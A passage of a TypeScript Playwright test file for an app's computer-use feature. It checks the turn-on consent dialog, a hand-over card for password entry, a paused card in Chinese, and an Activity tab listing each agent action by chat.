    expect(task).toEqual({ conversation: main, chat: "Main chat", mainChat: true, state: "working" });
    await chat([call("open_app", { app: "QA Mail" })], { conversation: main });
    const side = ((await (await api("/api/conversations", "POST", model)).json()) as { id: number }).id;
    expect((await api(`/api/conversations/${side}`, "PATCH", { title: "Groceries" })).status).toBe(200);
    hold = () => api(`/api/conversations/${side}`, "PATCH", { title: "Lunch with Ada" });
    await chat([call("open_app", { app: "QA Mail" }), call("observe", { screenshot: false })], { conversation: side });
    expect(mac.messages.filter(message => message.type === "agent" && message.on).map(({ type: _type, on: _on, ...rest }) => rest)).toEqual([
      { chat: "Main chat", mainChat: true }, { chat: "Main chat", mainChat: true }, { chat: "Groceries" }, { chat: "Lunch with Ada" }]);
    const activity = (await (await api("/api/computer/agent")).json()) as { actions: { conversation: number; chat: string; mainChat?: true; action: string }[] };
    expect(activity.actions.map(({ conversation, chat, mainChat, action }) => ({ conversation, chat, mainChat, action })) as unknown).toEqual([
      { conversation: side, chat: "Lunch with Ada", action: "observe" }, { conversation: side, chat: "Groceries", action: "open_app" },
      { conversation: main, chat: "Main chat", mainChat: true, action: "open_app" }, { conversation: main, chat: "Main chat", mainChat: true, action: "open_app" }]);
  });
}, 60_000);

test("Computer use UI CU-06/08/10/12/14 the turn-on row, the hand-over and paused cards and the Activity tab in the browser, in English and Chinese", async () => {
  const { chromium } = await import(Bun.resolveSync("playwright-core", join(ROOT, "apps/linux"))) as typeof import("../../../../../apps/linux/node_modules/playwright-core");
  const browser = await chromium.launch({ headless: true });
  const shots = process.env.OPENOX_TEST_ARTIFACTS;
  try {
    await fixture({ remote: true, rich: true, on: false }, async ({ origin, api, localCookie, bridge, chat }) => {
      const desk = desktop();
      let mac!: Bridge, poke = false;
      mac = await bridge(ready, command => {
        if (poke && command.op === "act" && command.action === "click") mac.send({ type: "local-input" });
        return desk(command);
      });
      const conversation = async () => ((await (await api("/api/conversations", "POST", { model: { provider: "custom", modelId: "fixture" } })).json()) as { id: number }).id;
      const onboarded = async (page: import("../../../../../apps/linux/node_modules/playwright-core").Page) => {
        const start = page.getByTestId("onboarding-start");
        if (await start.waitFor({ timeout: 3_000 }).then(() => true, () => false)) { await start.click(); await page.getByTestId("onboarding").waitFor({ state: "hidden" }); }
      };
      const pair = async (width: number, language: "en" | "zh-Hans", colorScheme: "light" | "dark") => {
        const context = await browser.newContext({ viewport: { width, height: 860 }, serviceWorkers: "block", colorScheme });
        const page = await context.newPage();
        await page.route("**/*", route => new URL(route.request().url()).origin === origin ? route.continue() : route.abort());
        const { code } = (await (await api("/api/devices/pairing", "POST")).json()) as { code: string };
        await page.goto(origin); await page.evaluate(lang => localStorage.setItem("ox.language", lang), language); await page.reload();
        await page.getByTestId("pair-code").fill(code); await page.getByTestId("pair-name").fill(`Phone ${width}`); await page.getByTestId("pair-submit").click();
        await onboarded(page);
        return { context, page };
      };

      // CU-14: This Mac turns it on in Settings › Host and connections, after reading what the chat's model provider sees.
      const home = await browser.newContext({ viewport: { width: 1280, height: 860 }, serviceWorkers: "block", locale: "en-US" });
      const [name, ...value] = localCookie.split("=");
      await home.addCookies([{ name: name!, value: value.join("="), url: origin }]);
      const mine = await home.newPage();
      await mine.goto(origin); await onboarded(mine);
      await mine.goto(`${origin}/#/settings/connections`); await mine.reload();
      const row = mine.getByTestId("connection-computer-use");
      await row.waitFor();
      for (const text of ["Let OpenOx use this Mac", "Off", "Turn on"]) expect(await row.innerText()).toContain(text);
      await mine.getByTestId("connection-computer-use-switch").click();
      const dialog = mine.getByTestId("computer-use-on-dialog");
      await dialog.waitFor();
      const warning = await dialog.innerText();
      expect(warning).toContain("While it works on a task, the chat's model provider sees screenshots and an outline of the screen. Nothing is sent outside a task.");
      if (shots) await mine.screenshot({ path: join(shots, "computer-use-turn-on-1280.png"), animations: "disabled" });
      await dialog.getByTestId("dialog-confirm").click();
      await mine.getByTestId("connection-computer-use").getByText("Turn off").waitFor();
      expect(((await (await api("/api/computer/agent")).json()) as { enabled: boolean }).enabled).toBe(true);
      await home.close();

      // A paired device sees the state read-only; the hand-over card offers the Desktop page in control mode and Done.
      const { context, page } = await pair(1280, "en", "light");
      await page.goto(`${origin}/#/settings/connections`); await page.reload();
      await page.getByTestId("connection-computer-use").waitFor();
      for (const text of ["Let OpenOx use this Mac", "On"]) expect(await page.getByTestId("connection-computer-use").innerText()).toContain(text);
      expect(await page.getByTestId("connection-computer-use-switch").count()).toBe(0);
      const id = await conversation();
      const handing = chat([call("open_app", { app: "QA Vault" }), call("observe", { screenshot: false }), call("act", { action: "type", target: { element: "v1" }, text: "x" })],
        { conversation: id, answer: () => undefined });
      await page.goto(`${origin}/#/c/${id}`); await page.reload();
      const card = page.getByTestId("pending-desktop");
      await card.waitFor({ timeout: 15_000 });
      expect(await card.locator(".request-title").innerText()).toBe("Your turn in QA Vault");
      expect(await card.locator(".request-prompt").innerText())
        .toBe(`Fill in "Master key" yourself on ${hostName} or from the Desktop page, then choose Done. The assistant never types passwords, codes or card details.`);
      expect(await card.getByRole("button").allInnerTexts()).toEqual(["Open Desktop", "Done", "Cancel"]);
      if (shots) await page.screenshot({ path: join(shots, "computer-use-handoff-1280.png"), animations: "disabled" });
      await card.getByTestId("desktop-open").click();
      await page.locator('[data-testid="desktop-page"][data-mode="control"]').waitFor();
      await page.goto(`${origin}/#/c/${id}`);
      await page.getByTestId("pending-desktop").getByTestId("desktop-done").click();
      expect(parsed((await handing).results[2]!)).toMatchObject({ handedOff: true, app: vault });
      await page.getByTestId("resolved-desktop").waitFor();

      // CU-10: the agent panel's Activity names the app and the chat for each step: Main chat by that name, another chat by its title on one line.
      const main = ((await (await api("/api/conversations/main", "POST", { model: { provider: "custom", modelId: "fixture" } })).json()) as { id: number }).id;
      await chat([call("open_app", { app: "QA Notes" })], { conversation: main });
      const long = "Plan the week: groceries, the dentist on Thursday, a birthday present for Ada and the reply about lunch on Friday";
      expect((await api(`/api/conversations/${id}`, "PATCH", { title: long })).status).toBe(200);
      const tab = page.getByTestId("muse-agent-activity");
      if (!await tab.waitFor({ timeout: 3_000 }).then(() => true, () => false)) await page.locator('[data-testid="agent-presence-avatar"]:visible, [data-testid="muse-agent-open"]:visible').first().click();
      await page.getByTestId("muse-agent-activity").click();
      const activity = page.getByTestId("computer-activity");
      await activity.waitFor();
      expect(await page.getByTestId("computer-activity-heading").innerText()).toBe(`On ${hostName}`);
      await activity.getByTestId("computer-action").first().filter({ hasText: "Opened QA Notes" }).waitFor();
      await activity.getByTestId("computer-action-chat").filter({ hasText: long }).first().waitFor();
      const rows = await activity.getByTestId("computer-action").allInnerTexts();
      expect(rows.map(text => text.split("\n")[0])).toEqual(["Opened QA Notes", "Handed to you in QA Vault", "Looked at QA Vault", "Opened QA Vault"]);
      const chats = activity.getByTestId("computer-action-chat");
      expect(await chats.allInnerTexts()).toEqual(["Main chat", long, long, long]);
      const lines = await chats.evaluateAll(elements => elements.map(element => ({ clipped: element.scrollWidth > element.clientWidth, height: element.getBoundingClientRect().height })));
      expect(lines.map(line => line.clipped)).toEqual([false, true, true, true]);
      expect(new Set(lines.map(line => line.height)).size).toBe(1);
      if (shots) await page.screenshot({ path: join(shots, "computer-use-activity-1280.png"), animations: "disabled" });
      await context.close();

      // CU-12 in Chinese on a phone: the paused card and Continue.
      const phone = await pair(390, "zh-Hans", "dark");
      poke = true;
      const pausedID = await conversation();
      const pausing = chat([call("open_app", { app: "QA Notes" }), call("act", { action: "click", target: { x: 0.5, y: 0.5 } }), call("act", { action: "type", text: "Eggs" })],
        { conversation: pausedID, answer: () => undefined });
      await phone.page.goto(`${origin}/#/c/${pausedID}`); await phone.page.reload();
      const paused = phone.page.getByTestId("pending-desktop");
      await paused.waitFor({ timeout: 15_000 });
      expect(await paused.locator(".request-title").innerText()).toBe("你在使用 Mac，已暂停");
      expect(await paused.locator(".request-prompt").innerText()).toBe(`有人正在使用 ${hostName} 的鼠标或键盘。用完后点“继续”，OpenOx 会先重新查看屏幕，再进行下一步。`);
      expect(await paused.getByRole("button").allInnerTexts()).toEqual(["打开桌面", "继续", "取消"]);
      expect(await phone.page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
      if (shots) await phone.page.screenshot({ path: join(shots, "computer-use-paused-390-zh-dark.png"), animations: "disabled" });
      await paused.getByTestId("desktop-done").click();
      expect(parsed((await pausing).results[2]!)).toEqual({ paused: true });
      poke = false;
      await phone.context.close();
    });
  } finally { await browser.close(); }
}, 180_000);
